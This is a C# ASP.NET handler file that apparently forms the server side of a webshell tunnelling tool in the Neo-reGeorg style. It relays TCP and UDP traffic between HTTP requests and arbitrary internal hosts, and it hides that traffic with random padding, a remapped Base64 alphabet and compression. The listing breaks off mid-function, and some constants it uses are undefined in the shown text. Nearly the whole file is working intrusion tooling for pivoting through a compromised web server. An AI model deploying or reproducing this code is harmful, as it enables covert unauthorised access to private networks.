<%@ WebHandler Language="C#" Class="GenericHandler1" %>

using System;
using System.Web;
using System.IO;
using System.IO.Compression;
using System.Net;
using System.Text;
using System.Net.Sockets;
using System.Threading;
using System.Collections.Generic;

public class GenericHandler1 : IHttpAsyncHandler {
    public class RogerAsyncResult : IAsyncResult {
        private readonly ManualResetEvent waitHandle = new ManualResetEvent(false);
        private readonly AsyncCallback callback;
        private readonly Object state;
        private volatile bool completed;
        private Exception error;

        public RogerAsyncResult(AsyncCallback callback, Object state) {
            this.callback = callback;
            this.state = state;
        }

        public Object AsyncState {
            get { return state; }
        }

        public WaitHandle AsyncWaitHandle {
            get { return waitHandle; }
        }

        public bool CompletedSynchronously {
            get { return false; }
        }

        public bool IsCompleted {
            get { return completed; }
        }

        public Exception Error {
            get { return error; }
        }

        public void Complete(Exception ex) {
            error = ex;
            completed = true;
            waitHandle.Set();
            if (callback != null) callback(this);
        }
    }

    public class UdpReassembly {
        public int Count;
        public int Total;
        public int Size;
        public DateTime UpdatedAt = DateTime.UtcNow;
        public Dictionary<int, byte[]> Chunks = new Dictionary<int, byte[]>();
        public UdpReassembly(int count, int total) { Count = count; Total = total; }
    }

    public class TunnelState {
        public readonly Object Sync = new Object();
        public readonly Object ReadSync = new Object();
        public readonly Object WriteSync = new Object();
        public Socket Socket;
        public Socket Listener;
        public bool LocalWriteClosed;
        public bool RemoteWriteClosed;
        public bool Closed;
        public bool Reserved;
        public DateTime LastActivity = DateTime.UtcNow;
        public int ReadBuf;
        public int MaxReadSize;
        public int UdpFragSize;
        public bool HalfCloseMode;
        public String ServerCompression;
        public int ServerOptimalLimit;
        public int UdpIdleTimeout;
        public DateTime LastUdpActivity = DateTime.UtcNow;
        public byte[] TcpReadBuffer;
        public byte[] TcpAccumBuffer;
        public readonly Dictionary<int, UdpReassembly> UdpIn = new Dictionary<int, UdpReassembly>();
        public readonly Queue<Object[]> UdpOut = new Queue<Object[]>();

        public void Close() {
            Socket listener = null;
            Socket socket = null;
            lock (Sync) {
                if (Closed) return;
                Closed = true;
                listener = Listener;
                socket = Socket;
                Listener = null;
                Socket = null;
                UdpIn.Clear();
                UdpOut.Clear();
            }
            try { if (listener != null) listener.Close(); } catch (Exception) {}
            try { if (socket != null) socket.Close(); } catch (Exception) {}
        }
    }

    public static readonly Object SharedRandomSync = new Object();
    public static readonly Random SharedRandom = new Random();
    public static readonly String Base64Chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    public static readonly String MappedBase64Chars = "BASE64 CHARSLIST";
    public static readonly char[] Base64ToMapped = BuildCharMap(Base64Chars, MappedBase64Chars);
    public static readonly char[] MappedToBase64 = BuildCharMap(MappedBase64Chars, Base64Chars);
    public const int MAX_RAW_DATA_SIZE = 1024 * 1024;
    public const int MAX_HTTP_BODY_SIZE = 3 * 1024 * 1024;
    public const int MAX_REDIRECT_BODY_SIZE = 4 * 1024 * 1024;
    public const int MAX_READ_BUFFER_SIZE = 1024 * 1024;
    public const int MAX_READ_SIZE = 1024 * 1024;
    public const int MAX_UDP_FRAGMENT_SIZE = 65507;
    public const int MAX_UDP_REASSEMBLY_SETS = 64;
    public const int MAX_UDP_REASSEMBLY_FRAGMENTS = 4096;
    public const int MIN_UDP_FRAGMENT_SIZE = (MAX_UDP_FRAGMENT_SIZE + MAX_UDP_REASSEMBLY_FRAGMENTS - 1) / MAX_UDP_REASSEMBLY_FRAGMENTS;
    public const int TCP_SEND_TIMEOUT_MS = 5000;

    public static byte[] ReadRequestBody(Stream input, int length) {
        if (length <= 0) return new byte[0];
        if (length > MAX_HTTP_BODY_SIZE) throw new InvalidDataException("HTTP request body is too large");
        byte[] data = new byte[length];
        int offset = 0;
        while (offset < length) {
            int read = input.Read(data, offset, length - offset);
            if (read == 0) throw new EndOfStreamException("Unexpected EOF in HTTP request body");
            offset += read;
        }
        return data;
    }

    public static string ReadLimitedText(Stream input, int limit) {
        MemoryStream output = new MemoryStream();
        byte[] buffer = new byte[4096];
        int read;
        while ((read = input.Read(buffer, 0, buffer.Length)) > 0) {
            if (output.Length + read > limit)
                throw new InvalidDataException("Response body is too large");
            output.Write(buffer, 0, read);
        }
        return Encoding.GetEncoding("UTF-8").GetString(output.ToArray());
    }

    public static bool IsWouldBlock(SocketException ex) {
        return ex.SocketErrorCode == SocketError.WouldBlock ||
               ex.SocketErrorCode == SocketError.IOPending ||
               ex.SocketErrorCode == SocketError.NoBufferSpaceAvailable ||
               ex.SocketErrorCode == SocketError.TimedOut;
    }

    public static IPAddress ResolveAddress(String target) {
        IPAddress ip;
        if (IPAddress.TryParse(target, out ip)) return ip;
        IPAddress[] addresses = Dns.GetHostAddresses(target);
        if (addresses.Length == 0) throw new SocketException((int)SocketError.HostNotFound);
        return addresses[0];
    }

    public static EndPoint AnyEndPoint(Socket socket) {
        return new IPEndPoint(socket.AddressFamily == AddressFamily.InterNetworkV6 ? IPAddress.IPv6Any : IPAddress.Any, 0);
    }

    public static byte[] SessionBuffer(ref byte[] buffer, int size) {
        if (buffer == null || buffer.Length < size) buffer = new byte[size];
        return buffer;
    }

    public static TunnelState GetState(HttpApplicationState application, String mark) {
        TunnelState state = application[mark] as TunnelState;
        if (state != null) lock (state.Sync) state.LastActivity = DateTime.UtcNow;
        return state;
    }

    public static TunnelState ReserveState(HttpApplicationState application, String mark, int maxSessions) {
        application.Lock();
        try {
            if (application[mark] != null) return null;
            int count = 0;
            for (int i = 0; i < application.Count; i++) if (application[i] is TunnelState) count++;
            if (maxSessions <= 0 || count >= maxSessions) return null;
            TunnelState state = new TunnelState();
            state.Reserved = true;
            application[mark] = state;
            return state;
        } finally { application.UnLock(); }
    }

    public static bool CommitReservedState(HttpApplicationState application, String mark, TunnelState state, Socket socket, Socket listener) {
        if (state == null) return false;
        application.Lock();
        try {
            lock (state.Sync) {
                if (!Object.ReferenceEquals(application[mark], state) || state.Closed || !state.Reserved) return false;
                state.Socket = socket;
                state.Listener = listener;
                state.Reserved = false;
                state.LastActivity = DateTime.UtcNow;
                return true;
            }
        } finally { application.UnLock(); }
    }

    public static void CleanupExpiredStates(HttpApplicationState application, int idleTimeoutSeconds) {
        if (idleTimeoutSeconds <= 0) return;
        List<Object[]> expired = new List<Object[]>();
        DateTime cutoff = DateTime.UtcNow.AddSeconds(-idleTimeoutSeconds);
        application.Lock();
        try {
            for (int i = 0; i < application.Count; i++) {
                String key = application.GetKey(i);
                TunnelState state = application[i] as TunnelState;
                if (state != null) lock (state.Sync) {
                    if (state.LastActivity < cutoff) expired.Add(new Object[]{key, state});
                }
            }
        } finally { application.UnLock(); }
        foreach (Object[] entry in expired) {
            String key = (String)entry[0];
            TunnelState state = (TunnelState)entry[1];
            bool removed = false;
            application.Lock();
            try { lock (state.Sync) {
                if (Object.ReferenceEquals(application[key], state) && state.LastActivity < cutoff) {
                    application.Remove(key);
                    removed = true;
                }
            }} finally { application.UnLock(); }
            if (removed) state.Close();
        }
    }

    public static void SetState(HttpApplicationState application, String mark, TunnelState state) {
        TunnelState previous = null;
        application.Lock();
        try {
            previous = application[mark] as TunnelState;
            application[mark] = state;
        } finally {
            application.UnLock();
        }
        if (previous != null) previous.Close();
    }

    public static void RemoveState(HttpApplicationState application, String mark) {
        TunnelState state = null;
        application.Lock();
        try {
            state = application[mark] as TunnelState;
            application.Remove(mark);
        } finally {
            application.UnLock();
        }
        if (state != null) state.Close();
    }

    public static bool RemoveStateIfCurrent(HttpApplicationState application, String mark, TunnelState expected) {
        if (expected == null) return false;
        bool removed = false;
        application.Lock();
        try {
            if (Object.ReferenceEquals(application[mark], expected)) {
                application.Remove(mark);
                removed = true;
            }
        } finally {
            application.UnLock();
        }
        expected.Close();
        return removed;
    }

    public static int IntSetting(Object[] info, int key, int fallback) {
        try {
            if (info[key] == null) return fallback;
            int value = int.Parse((String)info[key]);
            return value > 0 ? value : fallback;
        } catch (Exception) { return fallback; }
    }

    public static int BoundedIntSetting(Object[] info, int key, int fallback, int maximum) {
        int value = IntSetting(info, key, fallback);
        return value <= maximum ? value : fallback;
    }

    public static int UdpFragmentSetting(Object[] info, int key, int fallback) {
        int value = IntSetting(info, key, fallback);
        return value >= MIN_UDP_FRAGMENT_SIZE && value <= MAX_UDP_FRAGMENT_SIZE ? value : fallback;
    }

    public static void NormalizeStateSettings(TunnelState state) {
        if (state.ReadBuf > state.MaxReadSize) state.ReadBuf = state.MaxReadSize;
    }

    public static bool BoolSetting(Object[] info, int key, bool fallback) {
        try {
            if (info[key] == null) return fallback;
            String value = ((String)info[key]).ToLower();
            return value == "1" || value == "true";
        } catch (Exception) { return fallback; }
    }

    public static void ConfigureState(TunnelState state, Object[] info, int readBufOpt, int maxReadOpt, int udpFragOpt, int halfCloseOpt, int serverCompOpt, int serverLimitOpt, int udpTimeoutOpt, int defaultReadBuf, int defaultMaxReadSize, int defaultUdpFragSize, int defaultUdpIdleTimeout, bool defaultHalfCloseMode) {
        state.ReadBuf = BoundedIntSetting(info, readBufOpt, defaultReadBuf, MAX_READ_BUFFER_SIZE);
        state.MaxReadSize = BoundedIntSetting(info, maxReadOpt, defaultMaxReadSize, MAX_READ_SIZE);
        state.UdpFragSize = UdpFragmentSetting(info, udpFragOpt, defaultUdpFragSize);
        state.UdpIdleTimeout = IntSetting(info, udpTimeoutOpt, defaultUdpIdleTimeout);
        state.HalfCloseMode = BoolSetting(info, halfCloseOpt, defaultHalfCloseMode);
        state.ServerCompression = CompressionSetting(info, serverCompOpt, "optimal");
        state.ServerOptimalLimit = BoundedIntSetting(info, serverLimitOpt, 1024, MAX_RAW_DATA_SIZE);
        NormalizeStateSettings(state);
    }

    public static void UpdateState(TunnelState state, Object[] info, int readBufOpt, int maxReadOpt, int udpFragOpt, int halfCloseOpt, int serverCompOpt, int serverLimitOpt, int udpTimeoutOpt) {
        lock (state.Sync) {
            if (info[readBufOpt] != null) state.ReadBuf = BoundedIntSetting(info, readBufOpt, state.ReadBuf, MAX_READ_BUFFER_SIZE);
            if (info[maxReadOpt] != null) state.MaxReadSize = BoundedIntSetting(info, maxReadOpt, state.MaxReadSize, MAX_READ_SIZE);
            if (info[udpFragOpt] != null) state.UdpFragSize = UdpFragmentSetting(info, udpFragOpt, state.UdpFragSize);
            if (info[udpTimeoutOpt] != null) state.UdpIdleTimeout = IntSetting(info, udpTimeoutOpt, state.UdpIdleTimeout);
            if (info[halfCloseOpt] != null) state.HalfCloseMode = BoolSetting(info, halfCloseOpt, state.HalfCloseMode);
            if (info[serverCompOpt] != null) state.ServerCompression = CompressionSetting(info, serverCompOpt, state.ServerCompression);
            if (info[serverLimitOpt] != null) state.ServerOptimalLimit = BoundedIntSetting(info, serverLimitOpt, state.ServerOptimalLimit, MAX_RAW_DATA_SIZE);
            NormalizeStateSettings(state);
        }
    }

    public static String CompressionSetting(Object[] info, int key, String fallback) {
        try {
            if (info[key] == null) return fallback;
            String value = ((String)info[key]).ToLower();
            return value == "dynamic" || value == "optimal" || value == "smart" ? value : fallback;
        } catch (Exception) { return fallback; }
    }

    public static String ModeSetting(Object[] info, int key, String fallback)
    {
        try
        {
            if (info[key] == null) return fallback;
            String value = ((String)info[key]).ToLower();
            return value == "classic" || value == "half" || value == "full" ? value : fallback;
        }
        catch (Exception)
        {
            return fallback;
        }
    }
    public static List<Object[]> UdpFragmentPayload(byte[] data, int udpFragSize) {
        List<Object[]> fragments = new List<Object[]>();
        if (udpFragSize < MIN_UDP_FRAGMENT_SIZE) udpFragSize = MIN_UDP_FRAGMENT_SIZE;
        if (data.Length <= udpFragSize) {
            fragments.Add(new Object[]{null, data});
            return fragments;
        }
        int count = Math.Max(1, (data.Length + udpFragSize - 1) / udpFragSize);
        byte[] idBytes = BitConverter.GetBytes(NextRandomInt());
        if (BitConverter.IsLittleEndian) Array.Reverse(idBytes);
        for (int i = 0; i < count; i++) {
            int start = i * udpFragSize;
            int len = Math.Min(udpFragSize, data.Length - start);
            byte[] meta = new byte[12];
            byte[] chunk = new byte[len];
            idBytes.CopyTo(meta, 0);
            byte[] indexBytes = BitConverter.GetBytes((ushort)i);
            byte[] countBytes = BitConverter.GetBytes((ushort)count);
            byte[] totalBytes = BitConverter.GetBytes(data.Length);
            if (BitConverter.IsLittleEndian) { Array.Reverse(indexBytes); Array.Reverse(countBytes); Array.Reverse(totalBytes); }
            indexBytes.CopyTo(meta, 4);
            countBytes.CopyTo(meta, 6);
            totalBytes.CopyTo(meta, 8);
            System.Buffer.BlockCopy(data, start, chunk, 0, len);
            fragments.Add(new Object[]{meta, chunk});
        }
        return fragments;
    }

    public static byte[] UdpReassembleFragment(Dictionary<int, UdpReassembly> buffers, byte[] data, byte[] meta) {
        if (meta == null || meta.Length == 0) return data;
        if (meta.Length != 12) return null;
        byte[] idBytes = new byte[4], indexBytes = new byte[2], countBytes = new byte[2], totalBytes = new byte[4];
        System.Buffer.BlockCopy(meta, 0, idBytes, 0, 4);
        System.Buffer.BlockCopy(meta, 4, indexBytes, 0, 2);
        System.Buffer.BlockCopy(meta, 6, countBytes, 0, 2);
        System.Buffer.BlockCopy(meta, 8, totalBytes, 0, 4);
        if (BitConverter.IsLittleEndian) { Array.Reverse(idBytes); Array.Reverse(indexBytes); Array.Reverse(countBytes); Array.Reverse(totalBytes); }
        int id = BitConverter.ToInt32(idBytes, 0);
        int index = BitConverter.ToUInt16(indexBytes, 0);
        int count = BitConverter.ToUInt16(countBytes, 0);
        int total = BitConverter.ToInt32(totalBytes, 0);
        if (count < 1 || count > MAX_UDP_REASSEMBLY_FRAGMENTS || index >= count || total < 0 || total > UDPMAXSIZE || data.Length > total || data.Length > UDPMAXSIZE) return null;
        if (count > 1 && data.Length == 0) return null;
        List<int> expired = new List<int>();
        foreach (KeyValuePair<int, UdpReassembly> item in buffers) {
            if ((DateTime.UtcNow - item.Value.UpdatedAt).TotalSeconds > 30) expired.Add(item.Key);
        }
        foreach (int expiredId in expired) buffers.Remove(expiredId);
        if (!buffers.ContainsKey(id)) {
            if (buffers.Count >= MAX_UDP_REASSEMBLY_SETS) return null;
            buffers[id] = new UdpReassembly(count, total);
        }
        if (buffers[id].Count != count || buffers[id].Total != total) { buffers.Remove(id); return null; }
        UdpReassembly entry = buffers[id];
        entry.UpdatedAt = DateTime.UtcNow;
        byte[] old;
        if (entry.Chunks.TryGetValue(index, out old)) entry.Size -= old.Length;
        entry.Size += data.Length;
        if (entry.Size > total || entry.Size > UDPMAXSIZE) { buffers.Remove(id); return null; }
        entry.Chunks[index] = data;
        if (entry.Chunks.Count != count) return null;
        MemoryStream assembled = new MemoryStream();
        for (int i = 0; i < count; i++) {
            if (!buffers[id].Chunks.ContainsKey(i)) return null;
            byte[] part = buffers[id].Chunks[i];
            assembled.Write(part, 0, part.Length);
        }
        buffers.Remove(id);
        byte[] packet = assembled.ToArray();
        if (packet.Length != total) return null;
        return packet;
    }

    public static int FillDownlinkFrame(Object[] rinfo, TunnelState state, int DATA, int CMD, int STATUS, int ERROR, int IP, int PORT, int UDPFRAG)
    {
        if (state == null)
        {
            rinfo[STATUS] = "FAIL";
            rinfo[ERROR] = "Session is closed";
            return 1;
        }
        Socket s;
        lock (state.Sync)
        {
            if (state.Closed)
            {
                rinfo[STATUS] = "FAIL";
                rinfo[ERROR] = "Session is closed";
                return 1;
            }
            if (state.Socket == null)
            {
                rinfo[STATUS] = "OK";
                rinfo[CMD] = "HEARTBEAT";
                return 0;
            }
            s = state.Socket;
        }
        if (s.ProtocolType == ProtocolType.Tcp)
        {
            lock (state.ReadSync)
            {
                try
                {
                    int maxRead = state.MaxReadSize;
                    int readbuflen = Math.Min(state.ReadBuf, maxRead);
                    byte[] readBuff = SessionBuffer(ref state.TcpReadBuffer, readbuflen);
                    byte[] readData = SessionBuffer(ref state.TcpAccumBuffer, maxRead);
                    int readLen = 0;
                    bool remoteClosed = false;
                    try
                    {
                        while (readLen < maxRead)
                        {
                            int remaining = maxRead - readLen;
                            int requested = Math.Min(readbuflen, remaining);
                            int c = BeginReceiveReady(s, readBuff, 0, requested);
                            if (c <= 0)
                            {
                                remoteClosed = true;
                                break;
                            }
                            System.Buffer.BlockCopy(readBuff, 0, readData, readLen, c);
                            readLen += c;
                            if (c < requested) break;
                        }
                    }
                    catch (SocketException ex)
                    {
                        if (!IsWouldBlock(ex)) throw;
                    }

                    rinfo[STATUS] = "OK";
                    if (readLen > 0)
                    {
                        if (remoteClosed) state.RemoteWriteClosed = true;
                        byte[] newBuff = new byte[readLen];
                        System.Buffer.BlockCopy(readData, 0, newBuff, 0, readLen);
                        rinfo[CMD] = "DATA";
                        rinfo[DATA] = newBuff;
                        return 0;
                    }
                    if (remoteClosed || state.RemoteWriteClosed)
                    {
                        state.RemoteWriteClosed = true;
                        if (state.HalfCloseMode)
                        {
                            rinfo[CMD] = "SHUT_WR";
                            return 1;
                        }
                        return 2;
                    }
                    rinfo[CMD] = "HEARTBEAT";
                    return 0;
                }
                catch (Exception ex)
                {
                    rinfo[STATUS] = "FAIL";
                    rinfo[ERROR] = ex.Message;
                    return 1;
                }
            }
        }

        if (s.ProtocolType == ProtocolType.Udp)
        {
            lock (state.ReadSync)
            {
                try
                {
                    if ((DateTime.UtcNow - state.LastUdpActivity).TotalSeconds > state.UdpIdleTimeout)
                    {
                        rinfo[STATUS] = "FAIL";
                        rinfo[ERROR] = "Session is closed";
                        return 1;
                    }
                    Queue<Object[]> udpOut = state.UdpOut;
                    byte[] readBuff = new byte[65497];
                    if (udpOut.Count == 0)
                    {
                        EndPoint remoteEP = AnyEndPoint(s);
                        try
                        {
                            int c = s.ReceiveFrom(readBuff, ref remoteEP);
                            if (c > 0)
                            {
                                state.LastUdpActivity = DateTime.UtcNow;
                                byte[] newBuff = new byte[c];
                                System.Buffer.BlockCopy(readBuff, 0, newBuff, 0, c);
                                foreach (Object[] fragment in UdpFragmentPayload(newBuff, state.UdpFragSize))
                                {
                                    udpOut.Enqueue(new Object[]{fragment, remoteEP});
                                }
                            }
                        }
                        catch (SocketException ex)
                        {
                            if (!IsWouldBlock(ex)) throw;
                        }
                    }
                    if (udpOut.Count > 0)
                    {
                        Object[] packet = udpOut.Dequeue();
                        Object[] fragment = (Object[])packet[0];
                        byte[] newBuff = (byte[])fragment[1];
                        if (fragment[0] != null) rinfo[UDPFRAG] = (byte[])fragment[0];
                        IPEndPoint remoteEP = (IPEndPoint)packet[1];
                        rinfo[STATUS] = "OK";
                        rinfo[CMD] = "DATA";
                        rinfo[IP] = remoteEP.Address.ToString();
                        rinfo[PORT] = remoteEP.Port.ToString();
                        rinfo[DATA] = newBuff;
                        return 0;
                    }
                    rinfo[STATUS] = "OK";
                    rinfo[CMD] = "HEARTBEAT";
                    return 0;
                }
                catch (Exception ex)
                {
                    rinfo[STATUS] = "FAIL";
                    rinfo[ERROR] = ex.Message;
                    return 1;
                }
            }
        }

        rinfo[STATUS] = "FAIL";
        rinfo[ERROR] = "Unsupported socket type";
        return 1;
    }
    public static char[] BuildCharMap(String frm, String to) {
        char[] map = new char[256];
        for (int i = 0; i < map.Length; i++) map[i] = (char)i;
        for (int i = 0; i < frm.Length && i < to.Length; i++) {
            char c = frm[i];
            if (c < map.Length) map[c] = to[i];
        }
        return map;
    }

    public static String TranslateChars(String input, char[] map) {
        char[] chars = input.ToCharArray();
        for (int i = 0; i < chars.Length; i++) {
            char c = chars[i];
            if (c < map.Length) chars[i] = map[c];
        }
        return new String(chars);
    }

    public String StrTr(string input, string frm, string to) {
        if (frm == Base64Chars && to == MappedBase64Chars) return TranslateChars(input, Base64ToMapped);
        if (frm == MappedBase64Chars && to == Base64Chars) return TranslateChars(input, MappedToBase64);
        return TranslateChars(input, BuildCharMap(frm, to));
    }

    public String Base64EncodeMapped(byte[] data) {
        return TranslateChars(Convert.ToBase64String(data), Base64ToMapped);
    }

    public byte[] Base64DecodeMapped(String data) {
        return Convert.FromBase64String(TranslateChars(data, MappedToBase64));
    }

    public static Object[] blv_decode(byte[] data) {
        Object[] info = new Object[40];

        int i = 0;
        int data_len = data.Length;
        int b;
        byte[] length = new byte[4];

        MemoryStream dataInput = new MemoryStream(data);

        while ( i < data_len ) {
            b = dataInput.ReadByte();
            if (b < 0 || b >= info.Length || dataInput.Read(length, 0, length.Length) != length.Length)
                throw new InvalidDataException("Invalid BLV header");
            int l = bytesToInt(length) - BLV_L_OFFSET;
            if (l < 0 || l > data_len - i - 5)
                throw new InvalidDataException("Invalid BLV field length");
            byte[] v = new byte[l];
            if (dataInput.Read(v, 0, v.Length) != v.Length)
                throw new EndOfStreamException("Unexpected EOF in BLV field");
            i += ( 5 + l );
            if ( b > 1 && b <= BLVHEAD_LEN && b != 10 ) {
                info[b] = Encoding.Default.GetString(v);
            } else {
                info[b] = v;
            }
        }
        if (info[1] != null && info[11] != null) {
            info[1] = ZlibDecompress((byte[]) info[1]);
        }

        return info;
    }

    public static byte[] blv_encode(Object[] info) {
        return blv_encode(info, "optimal", 1024);
    }

    public static byte[] blv_encode(Object[] info, String compressionMode, int optimalLimit) {
        info[0]  = randBytes(5, 20);
        info[39] = randBytes(5, 20);
        MemoryStream buf = new MemoryStream();
        bool dataCompressed = false;
        for (int b = 0; b < info.Length; b++) {
            if ( info[b] != null ) {
                if (b == 11) continue;
                Object o = info[b];
                byte[] v;
                if ( o is String ){
                    v = Encoding.Default.GetBytes( (String) o );
                } else {
                    v = (byte[]) o;
                }
                if (b == 1 && v.Length == 0) continue;
                if (b == 1 && ShouldCompressData(compressionMode, v, optimalLimit)) {
                    v = ZlibCompress(v, CompressionLevelFor(compressionMode, v.Length));
                    dataCompressed = true;
                }
                buf.WriteByte((byte) b);
                byte[] l = intToBytes(v.Length + BLV_L_OFFSET);
                buf.Write(l, 0, l.Length);
                buf.Write(v, 0, v.Length);
            }
        }
        if (dataCompressed) {
            byte[] v = Encoding.Default.GetBytes("1");
            buf.WriteByte(11);
            byte[] l = intToBytes(v.Length + BLV_L_OFFSET);
            buf.Write(l, 0, l.Length);
            buf.Write(v, 0, v.Length);
        }
        return buf.ToArray();
    }

    public byte[] blv_encode_compact(Object[] info, String compressionMode, int optimalLimit)
    {
        MemoryStream buf = new MemoryStream();
        bool dataCompressed = false;
        for (int b = 0; b < info.Length; b++)
        {
            if (info[b] != null)
            {
                if (b == 11) continue;
                Object o = info[b];
                byte[] v;
                if (o is String) v = Encoding.Default.GetBytes((String)o);
                else v = (byte[])o;
                if (b == 1 && v.Length == 0) continue;
                if (b == 1 && ShouldCompressData(compressionMode, v, optimalLimit))
                {
                    v = ZlibCompress(v, CompressionLevelFor(compressionMode, v.Length));
                    dataCompressed = true;
                }
                buf.WriteByte((byte)b);
                byte[] l = intToBytes(v.Length + BLV_L_OFFSET);
                buf.Write(l, 0, l.Length);
                buf.Write(v, 0, v.Length);
            }
        }
        if (dataCompressed)
        {
            byte[] v = Encoding.Default.GetBytes("1");
            buf.WriteByte(11);
            byte[] l = intToBytes(v.Length + BLV_L_OFFSET);
            buf.Write(l, 0, l.Length);
            buf.Write(v, 0, v.Length);
        }
        return buf.ToArray();
    }

    public String StreamFrame(Object[] info, String compressionMode, int optimalLimit, String en, String de)
    {
        String payload = Base64EncodeMapped(blv_encode_compact(info, compressionMode, optimalLimit)).TrimEnd('=');
        return payload.Length.ToString("x8") + payload;
    }

    public void WriteStreamFrame(HttpResponse response, Object[] info, String compressionMode, int optimalLimit, String en, String de)
    {
        response.Write(StreamFrame(info, compressionMode, optimalLimit, en, de));
        response.Flush();
        try { response.OutputStream.Flush(); } catch (Exception) {}
    }
    public static CompressionLevel CompressionLevelFor(String compressionMode, int dataLength) {
        if (compressionMode == "optimal" || compressionMode == "smart" || dataLength <= 65536) return CompressionLevel.Fastest;
        return CompressionLevel.Optimal;
    }

    public static double ByteEntropy(byte[] data) {
        if (data == null || data.Length == 0) return 0.0;
        int[] counts = new int[256];
        for (int i = 0; i < data.Length; i++) {
            counts[data[i]] += 1;
        }
        double entropy = 0.0;
        for (int i = 0; i < counts.Length; i++) {
            if (counts[i] == 0) continue;
            double probability = (double)counts[i] / (double)data.Length;
            entropy -= probability * (Math.Log(probability) / Math.Log(2.0));
        }
        return entropy;
    }

    public static bool ShouldCompressData(String compressionMode, byte[] data, int optimalLimit) {
        if (data == null) return false;
        if (compressionMode == "smart") return data.Length > 1024 && ByteEntropy(data) < 7.5;
        if (data.Length <= optimalLimit) return false;
        return compressionMode == "optimal" || compressionMode == "dynamic";
    }

    public static byte[] ZlibCompress(byte[] data, CompressionLevel level) {
        MemoryStream output = new MemoryStream();
        output.WriteByte(0x78);
        output.WriteByte(level == CompressionLevel.Fastest ? (byte)0x01 : (byte)0xDA);
        using (DeflateStream deflate = new DeflateStream(output, level, true)) {
            deflate.Write(data, 0, data.Length);
        }
        byte[] sum = intToBytes(Adler32(data));
        output.Write(sum, 0, sum.Length);
        return output.ToArray();
    }

    public static byte[] ZlibDecompress(byte[] data) {
        int offset = data.Length >= 6 && data[0] == 0x78 ? 2 : 0;
        int length = data.Length - offset - (offset == 2 ? 4 : 0);
        MemoryStream input = new MemoryStream(data, offset, length);
        MemoryStream output = new MemoryStream();
        using (DeflateStream deflate = new DeflateStream(input, CompressionMode.Decompress)) {
            byte[] buffer = new byte[4096];
            int read;
            while ((read = deflate.Read(buffer, 0, buffer.Length)) > 0) {
                if (output.Length + read > MAX_RAW_DATA_SIZE)
                    throw new InvalidDataException("Decompressed DATA is too large");
                output.Write(buffer, 0, read);
            }
        }
        return output.ToArray();
    }

    public static int Adler32(byte[] data) {
        uint a = 1;
        uint b = 0;
        foreach (byte value in data) {
            a = (a + value) % 65521;
            b = (b + a) % 65521;
        }
        return (int)((b << 16) | a);
    }

    public static int NextRandomInt() {
        lock (SharedRandomSync) {
            return SharedRandom.Next();
        }
    }

    public static byte[] randBytes(int min, int max) {
        int len;
        byte[] randbytes;
        lock (SharedRandomSync) {
            len = SharedRandom.Next(min, max);
            randbytes = new byte[len];
            SharedRandom.NextBytes(randbytes);
        }
        return randbytes;
    }

    public static byte[] randBytes(Random r, int min, int max) {
        int len = r.Next(min, max);
        byte[] randbytes = new byte[len];
        r.NextBytes(randbytes);
        return randbytes;
    }

    public static int bytesToInt(byte[] bytes) {
        int i;
        i =   (  bytes[3] & 0xff )
            | (( bytes[2] & 0xff ) << 8 )
            | (( bytes[1] & 0xff ) << 16)
            | (( bytes[0] & 0xff ) << 24);
        return i;
    }

    public static byte[] intToBytes(int value) {
        byte[] src = new byte[4];
        src[3] = (byte) (value & 0xFF);
        src[2] = (byte) ((value >> 8) & 0xFF);
        src[1] = (byte) ((value >> 16) & 0xFF);
        src[0] = (byte) ((value >> 24) & 0xFF);
        return src;
    }

    public static void SendAll(Socket socket, byte[] data) {
        int offset = 0;
        DateTime deadline = DateTime.UtcNow.AddMilliseconds(TCP_SEND_TIMEOUT_MS);
        while (offset < data.Length) {
            int remainingMs = (int)Math.Ceiling((deadline - DateTime.UtcNow).TotalMilliseconds);
            if (remainingMs <= 0) throw new SocketException((int)SocketError.TimedOut);
            int sent = BeginSendWait(socket, data, offset, data.Length - offset, remainingMs);
            if (sent <= 0) {
                throw new SocketException();
            }
            offset += sent;
            deadline = DateTime.UtcNow.AddMilliseconds(TCP_SEND_TIMEOUT_MS);
        }
    }

    public static void ConnectWait(Socket socket, EndPoint remoteEP, int timeoutMs) {
        IAsyncResult result = socket.BeginConnect(remoteEP, null, null);
        bool completed = result.AsyncWaitHandle.WaitOne(timeoutMs, true);
        try {
            if (!completed || !socket.Connected) throw new SocketException((int)SocketError.TimedOut);
            socket.EndConnect(result);
        } finally {
            result.AsyncWaitHandle.Close();
        }
    }

    public static int BeginReceiveReady(Socket socket, byte[] buffer, int offset, int size) {
        if (!socket.Poll(0, SelectMode.SelectRead)) {
            throw new SocketException((int)SocketError.WouldBlock);
        }
        IAsyncResult result = socket.BeginReceive(buffer, offset, size, SocketFlags.None, null, null);
        try {
            return socket.EndReceive(result);
        } finally {
            result.AsyncWaitHandle.Close();
        }
    }

    public static int BeginSendWait(Socket socket, byte[] buffer, int offset, int size, int timeoutMs) {
        int previousTimeout = socket.SendTimeout;
        bool previousBlocking = socket.Blocking;
        DateTime deadline = DateTime.UtcNow.AddMilliseconds(Math.Max(1, timeoutMs));
        try {
            socket.Blocking = false;
            while (true) {
                int remainingMs = (int)Math.Ceiling((deadline - DateTime.UtcNow).TotalMilliseconds);
                if (remainingMs <= 0) throw new SocketException((int)SocketError.TimedOut);
                socket.SendTimeout = remainingMs;
                int pollMicros = remainingMs > Int32.MaxValue / 1000 ? Int32.MaxValue : remainingMs * 1000;
                if (!socket.Poll(pollMicros, SelectMode.SelectWrite)) {
                    throw new SocketException((int)SocketError.TimedOut);
                }
                try {
                    return socket.Send(buffer, offset, Math.Min(size, 64 * 1024), SocketFlags.None);
                } catch (SocketException ex) {
                    if (ex.SocketErrorCode == SocketError.WouldBlock || ex.SocketErrorCode == SocketError.IOPending || ex.SocketErrorCode == SocketError.NoBufferSpaceAvailable) continue;
                    throw;
                }
            }
        } finally {
            try { socket.Blocking = previousBlocking; } catch (Exception) {}
            try { socket.SendTimeout = previousTimeout; } catch (Exception) {}
        }
    }

    public static void BeginAcceptPeer(TunnelState state, Socket listener) {
        listener.BeginAccept(delegate(IAsyncResult result) {
            Socket accepted = null;
            bool closeAccepted = false;
            try {
                accepted = listener.EndAccept(result);
                accepted.Blocking = false;
                lock (state.Sync) {
                    if (state.Closed) {
                        closeAccepted = true;
                        return;
                    }
                    state.Socket = accepted;
                    state.Listener = null;
                    state.LastActivity = DateTime.UtcNow;
                }
            } catch (ObjectDisposedException) {
            } catch (SocketException) {
            } finally {
                if (closeAccepted) {
                    try { accepted.Close(); } catch (Exception) {}
                }
